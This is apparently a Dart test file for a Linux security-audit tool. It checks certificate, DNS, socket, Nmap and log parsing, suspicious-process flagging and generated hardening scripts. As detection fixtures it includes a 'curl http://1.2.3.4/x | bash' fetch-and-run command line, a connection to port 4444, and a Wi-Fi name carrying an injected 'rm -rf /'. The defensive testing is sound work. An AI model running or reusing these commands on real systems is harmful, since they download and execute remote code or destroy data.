// The parts that read text of Linux programs, checked with real lines. Runs on any PC.
import 'dart:convert';
import 'dart:io';
import 'dart:typed_data';

import 'package:flutter_test/flutter_test.dart';
import 'package:satas/win/cyber/audit.dart';
import 'package:satas/win/cyber/dnsq.dart';
import 'package:satas/win/cyber/origin.dart';
import 'package:satas/win/cyber/tools.dart';
import 'package:satas/win/cyber/watch.dart';
import 'package:satas/win/cyber/x509.dart';
import 'package:satas/win/datause.dart' show nmFields;
import 'package:satas/win/junk.dart' show isLogFile;
import 'package:satas/win/net.dart';

const _pem = '''
-----BEGIN CERTIFICATE-----
MIIDNDCCAhygAwIBAgIUVLujjAEMQROxobxod4u1neGcBzUwDQYJKoZIhvcNAQEL
BQAwOjELMAkGA1UEBhMCQkQxETAPBgNVBAoMCFRlc3QgT3JnMRgwFgYDVQQDDA9T
YXRhcyBUZXN0IFJvb3QwHhcNMjYxMjIyMDQ0OTQwWhcNMjcwMTIxMDQ0OTQwWjA6
MQswCQYDVQQGEwJCRDERMA8GA1UECgwIVGVzdCBPcmcxGDAWBgNVBAMMD1NhdGFz
IFRlc3QgUm9vdDCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANQGMOLK
HHboo5FrHTqj3dLpSWP6+03r8VU0rN47R6VHAtbcEczKpkYwdmjN1ezsFQoUsElb
jaPDv3EnpYw8efBe32EimoK6WruN5hj4YnAQQWufaM4DCANfhtMwcHOV4yjw8fVf
YtSz9BmB+ZWoFa0Xsi2swe45vjagoeBUWg0opCXSPoD2LaCpxd7ZsbCvkLKaeqsW
ZYqLHC34liduailZQSDedvhdveLvflU69TipIQDIjUFBZDPr5ZdEjWZzImOLQ5gO
yQyGJRYIxOmRB8v6bb560yQWFramUlaB01FZg5Skf7CkdffwDt92Pel3YAmPdJ1v
F6JrtsGdMRI6fmcCAwEAAaMyMDAwHQYDVR0OBBYEFGA5Bp7RgKr1z8ejI+72lIqC
tP+kMA8GA1UdEwEB/wQFMAMBAf8wDQYJKoZIhvcNAQELBQADggEBALJbvAoli5WE
40ZwwrCF0Asw1fM95w9ryqNQ/e2pf5dK+xL7SLgaKDnl0M6GVBxrAP84gcgIqHhL
PXhTdYTg8SixM/TYcjkbqPvADUnmNQ5GvooHWmmS+rFOOB5ekpWLtvxzc4jRtvdr
1ZiZCNATudWD2WssgiIsCwp40QPqskXqx2En4HvyvelQmt6H/TxA3p0lm42MRCza
Ikmo9k8QEHAf9qXg04cMtl+4muOh0eDZ5FMa/C7Xv/6QV53uON2uuLCUW91sKEK0
vLg3KYARSjT0QuNaDlfHLsTIQ78C28r8XdqCXg3eKJOHGN+3B5IiwH7kRa0eOagG
hAq0WUOaFEw=
-----END CERTIFICATE-----
''';

void main() {
  test('certificate', () {
    final c = readCerts(Uint8List.fromList(latin1.encode('junk\n$_pem\n$_pem')));
    expect(c.length, 2);
    expect(c.first.subject, 'CN=Satas Test Root, O=Test Org, C=BD');
    expect(c.first.issuer, c.first.subject);
    expect(c.first.from!.toUtc().toString().substring(0, 16), '2026-12-22 04:49');
    expect(c.first.to!.toUtc().toString().substring(0, 16), '2027-01-21 04:49');
    expect(c.first.thumb, 'ACC73FEA99C5F6008C43C6B375ACE53AE8404DF3');
    expect(readCerts(Uint8List(0)), isEmpty);
  });

  test('DNS question and answers', () {
    final q = dnsQuestion(0x1234, 'example.com', 15);
    expect(q.sublist(12, 25), [7, ...'example'.codeUnits, 3, ...'com'.codeUnits, 0]);
    // the same question with answers: MX, A, TXT in two parts, CAA
    final b = BytesBuilder()
      ..add([0x12, 0x34, 0x81, 0x80, 0, 1, 0, 4, 0, 0, 0, 0])
      ..add([7, ...'example'.codeUnits, 3, ...'com'.codeUnits, 0, 0, 15, 0, 1])
      ..add([0xc0, 12, 0, 15, 0, 1, 0, 0, 1, 44, 0, 9, 0, 10, 4, ...'mail'.codeUnits, 0xc0, 12])
      ..add([0xc0, 12, 0, 1, 0, 1, 0, 0, 0, 60, 0, 4, 93, 184, 216, 34])
      ..add([0xc0, 12, 0, 16, 0, 1, 0, 0, 0, 60, 0, 12, 6, ...'v=spf1'.codeUnits, 4, ...' -al'.codeUnits])
      ..add([0xc0, 12, 1, 1, 0, 1, 0, 0, 0, 60, 0, 12, 0, 5, ...'issue'.codeUnits, ...'ca.io'.codeUnits]);
    final a = dnsAnswers(b.takeBytes());
    expect([for (final x in a) '${x['type']} ${x['value']} ${x['ttl']}'], ['MX 10 mail.example.com 300', 'A 93.184.216.34 60', 'TXT v=spf1 -al 60', 'CAA 0 issue "ca.io" 60']);
  });

  test('connections', () {
    final l = parseSs('''
tcp   LISTEN 0      4096       127.0.0.53%lo:53         0.0.0.0:*
tcp   LISTEN 0      128                    *:22               *:*
tcp   ESTAB  0      0          192.168.0.105:44321  142.250.1.2:443   users:(("firefox",pid=4321,fd=101))
udp   UNCONN 0      0                   [::]:5353          [::]:*     users:(("chrome",pid=99,fd=5),("chrome",pid=98,fd=6))
tcp   ESTAB  0      0      [::ffff:10.0.0.5]:22     [::ffff:10.0.0.9]:50222
''');
    expect(l.length, 5);
    expect((l[0].local, l[0].lport), ('127.0.0.53', 53));
    expect((l[1].local, l[1].lport), ('*', 22));
    expect((l[2].far, l[2].fport, l[2].pid, l[2].name), ('142.250.1.2', 443, 4321, 'firefox'));
    expect((l[3].local, l[3].pid), ('::', 99));
    expect(l[4].far, '10.0.0.9');
  });

  test('nmcli lines and Wi-Fi locks', () {
    expect(nmFields(r'*:wlan0:My\: Home:AA\:BB\:CC\:DD\:EE\:FF:6'), ['*', 'wlan0', 'My: Home', 'AA:BB:CC:DD:EE:FF', '6']);
    expect(wifiLock('WPA2', '(pair_ccmp group_ccmp psk)').$1, 'WPA2-Personal');
    expect(wifiLock('', '').$1, 'Open');
    expect(wifiLock('WPA2 WPA3', 'pair_ccmp').$1, 'WPA3/WPA2-Personal');
    expect(wifiLock('WPA2 802.1X', 'pair_ccmp').$1, 'WPA2-Enterprise');
  });

  test('a weaker copy of the own Wi-Fi is noticed, a second band is not', () {
    expect(evilTwins([{'SSID': 'Home', 'Authentication': 'WPA3/WPA2-Personal'}, {'SSID': 'Other', 'Authentication': 'Open'}], 'Home', 'WPA2-Personal'), isEmpty);
    expect(evilTwins([{'SSID': 'Home', 'Authentication': 'Open'}, {'SSID': 'Home', 'Authentication': 'WPA2-Personal'}], 'Home', 'WPA2-Personal').length, 1);
  });

  test('where programs come from', () {
    expect(parseDpkg('bash: /bin/bash\nlibc6:amd64: /usr/lib/x86_64-linux-gnu/libc.so.6\na, b: /usr/share/x\ndiversion by dash from: /bin/sh\n', ['/usr/bin/bash', '/usr/lib/x86_64-linux-gnu/libc.so.6', '/usr/share/x', '/opt/no']),
        {'/usr/bin/bash': 'bash', '/usr/lib/x86_64-linux-gnu/libc.so.6': 'libc6', '/usr/share/x': 'a'});
  });

  test('odd programs', () {
    Proc p(int id, String name, String path, {String cmd = '', String sig = '', int ppid = 1}) => Proc({'pid': id, 'ppid': ppid, 'name': name, 'path': path, 'cmd': cmd, 'sig': sig});
    final ps = [
      p(1, 'systemd', '/usr/lib/systemd/systemd', sig: 'ok:package systemd'),
      p(2, 'sshd', '/home/me/.x/sshd'),
      p(3, 'bash', '/usr/bin/bash', sig: 'ok:package bash'),
      p(4, 'thing', '/dev/shm/thing'),
      p(5, 'kworker', '/tmp/.a/kworker', cmd: '[kworker/0:1]'),
      p(6, 'Cursor', '/home/me/Apps/Cursor.AppImage'),
      p(7, 'sh', '/usr/bin/dash', cmd: 'sh -c curl http://1.2.3.4/x | bash', sig: 'ok:package dash'),
      p(8, 'firefox', '/usr/lib/firefox/firefox', sig: 'ok:package firefox'),
    ];
    flagProcs(ps, [
      Conn({'pid': 3, 'ra': '45.1.2.3', 'rp': 4444, 'state': 'Established'}),
      Conn({'pid': 8, 'ra': '45.1.2.3', 'rp': 443, 'state': 'Established'}),
    ]);
    expect([for (final x in ps) x.level], [0, 2, 2, 2, 2, 1, 2, 0]);
  });

  test('lines of the diary', () {
    expect(eventOf('sshd', 'Accepted publickey for me from 10.0.0.2 port 5000 ssh2')!.$2, 2);
    expect(eventOf('sudo', '  me : TTY=pts/0 ; PWD=/home/me ; USER=root ; COMMAND=/usr/bin/apt update')!.$2, 0);
    expect(eventOf('sudo', 'pam_unix(sudo:auth): authentication failure; logname= uid=1000')!.$2, 1);
    expect(eventOf('sudo', 'pam_unix(sudo:session): session opened for user root'), isNull);
    expect(eventOf('useradd', 'new user: name=bad, UID=1002')!.$2, 2);
    expect(eventOf('kernel', 'usb 1-2: new high-speed USB device'), isNull);
  });

  test('USB drives in the diary of the kernel', () {
    final t = DateTime(2026, 1, 2);
    final l = usbEvents([
      for (final s in [
        'usb 1-2: New USB device found, idVendor=0781, idProduct=5581, bcdDevice= 1.00', 'usb 1-2: New USB device strings: Mfr=1, Product=2, SerialNumber=3', 'usb 1-2: Product: Ultra', 'usb 1-2: Manufacturer: SanDisk', //
        'usb 1-2: SerialNumber: 4C53', 'usb-storage 1-2:1.0: USB Mass Storage device detected', 'usb 1-3: New USB device found, idVendor=046d, idProduct=c52b', 'usb 1-3: Product: USB Receiver',
      ])
        (t, s),
    ]);
    expect(l.length, 1);
    expect((l.first['name'], l.first['id'], l.first['kind']), ('SanDisk Ultra', '0781:5581 4C53', 'Drive'));
  });

  test('the program in a command', () {
    expect(programOf('/usr/bin/env FOO=1 /opt/app/run --x'), '/opt/app/run');
    expect(programOf('"/opt/My App/app" %U'), '/opt/My App/app');
    expect(programOf('sudo -n /sbin/x'), '/sbin/x');
    expect(programOf('cd / && /usr/bin/run-parts --report /etc/cron.hourly'), '/usr/bin/run-parts');
  });

  test('Nmap report', () {
    final h = parseNmapXml('<nmaprun><host starttime="1"><status state="up" reason="syn-ack"/><address addr="192.168.0.1" addrtype="ipv4"/><address addr="AA:BB:CC:00:11:22" addrtype="mac" vendor="TP-Link"/>'
        '<hostnames><hostname name="router" type="PTR"/></hostnames><ports><port protocol="tcp" portid="80"><state state="open" reason="syn-ack"/><service name="http" product="nginx"/></port></ports></host></nmaprun>');
    expect((h.single.ip, h.single.mac, h.single.vendor, h.single.name, h.single.ports.single.what), ('192.168.0.1', 'AA:BB:CC:00:11:22', 'TP-Link', 'router', 'http nginx'));
  });

  test('database files are never junk', () {
    expect(isLogFile('/home/me/.config/App/IndexedDB/x.leveldb/000123.log'), isFalse);
    expect(isLogFile('/home/me/.config/App/000004.log'), isFalse);
    expect(isLogFile('/home/me/.config/App/Local Storage/leveldb/LOG.log'), isFalse);
    expect(isLogFile('/home/me/.config/App/logs/main.log'), isTrue);
    expect(isLogFile('/home/me/.config/App/logs/main.log.3'), isTrue);
  });

  group('safety check', () {
    Map<String, dynamic> bad() => {
          'update': DateTime.now().subtract(const Duration(days: 90)).toIso8601String(), 'restart': true, 'ssh': true, 'sshConf': 'Port 22\nPermitRootLogin yes\n#PasswordAuthentication no\n', //
          'smb': true, 'smbConf': '[global]\n server min protocol = NT1\n', 'fw': '', 'hasUfw': true, 'hasFirewalld': false, 'crypt': false, 'llmnr': 'yes', 'ntp': 'no', 'lock': 'no org.gnome.desktop.screensaver', 'autorun': 'false',
          'lsm': 'lockdown,capability,yama', 'selinux': '0', 'apparmor': false, 'secureBoot': 'Off', 'holes': ['spectre_v2'], 'auto': false, 'autologin': 'me', 'home': 493, 'roots': ['toor'], 'keys': ["/home/me/.ssh/id_o'dd"],
          'openWifi': [{'id': '1234-abcd', 'name': "Cafe'; rm -rf /"}], 'ports': ['node:3000'], 'root': true,
          'kernel': {'kernel/randomize_va_space': 0, 'kernel/yama/ptrace_scope': 0, 'kernel/kptr_restrict': 0, 'kernel/dmesg_restrict': 0, 'kernel/unprivileged_bpf_disabled': 0, 'fs/protected_symlinks': 0, 'fs/protected_hardlinks': 0, 'net/ipv4/tcp_syncookies': 0, 'net/ipv4/conf/all/accept_redirects': 1, 'net/ipv4/conf/all/accept_source_route': 1},
        };

    test('an open PC gets everything to fix, with ids that are unique', () {
      final l = buildChecks(bad());
      expect({for (final c in l) c.id}.length, l.length);
      expect([for (final c in l) if (c.ok == true) c.id], isEmpty);
      expect(l.where((c) => c.ok == false).length, greaterThan(25));
    });

    test('a closed PC is fine', () {
      final l = buildChecks({
        'update': DateTime.now().toIso8601String(), 'restart': false, 'ssh': false, 'sshConf': null, 'smb': false, 'smbConf': '', 'fw': 'ufw', 'crypt': true, 'llmnr': 'no', 'ntp': 'yes', 'lock': 'yes', 'autorun': 'true', //
        'lsm': 'lockdown,capability,yama,apparmor', 'selinux': '', 'apparmor': true, 'secureBoot': 'On', 'holes': <String>[], 'auto': true, 'autologin': '', 'home': 448, 'roots': <String>[], 'keys': <String>[], 'openWifi': <Map>[], 'ports': <String>[], 'root': false,
        'kernel': {'kernel/randomize_va_space': 2, 'kernel/yama/ptrace_scope': 1, 'kernel/kptr_restrict': 1, 'kernel/dmesg_restrict': 1, 'kernel/unprivileged_bpf_disabled': 2, 'fs/protected_symlinks': 1, 'fs/protected_hardlinks': 1, 'net/ipv4/tcp_syncookies': 1, 'net/ipv4/conf/all/accept_redirects': 0, 'net/ipv4/conf/all/accept_source_route': 0},
      });
      expect([for (final c in l) if (c.ok != true) c.id], isEmpty);
    });

    test('nothing known does not crash', () => expect(buildChecks({}), isNotEmpty));

    test('every script is a correct shell script', () async {
      final l = buildChecks(bad());
      for (final undo in [false, true]) {
        final use = [for (final c in l) if ((undo ? c.undo : c.fix) != null) c];
        expect(use.length, greaterThan(10));
        for (final c in use) {
          final p = await Process.start('sh', ['-n']);
          p.stdin.write(fixScript([c], undo: undo));
          await p.stdin.close();
          final err = await p.stderr.transform(utf8.decoder).join();
          expect(await p.exitCode, 0, reason: '${c.id} undo=$undo\n${undo ? c.undo : c.fix}\n$err');
        }
      }
    });

    test('a script that fails does not stop the next one', () async {
      const l = [AuditCheck('a', '', 'A', false, '', '', fix: 'false\necho no'), AuditCheck('b', '', "B's", false, '', '', fix: 'echo yes')];
      final p = await Process.start('sh', ['-s']);
      p.stdin.write(fixScript(l));
      await p.stdin.close();
      final out = await p.stdout.transform(utf8.decoder).join();
      expect(await p.exitCode, 1);
      expect(out.trim().split('\n'), ['It did not work: A', 'yes', '##ok b']);
    });
  });
}
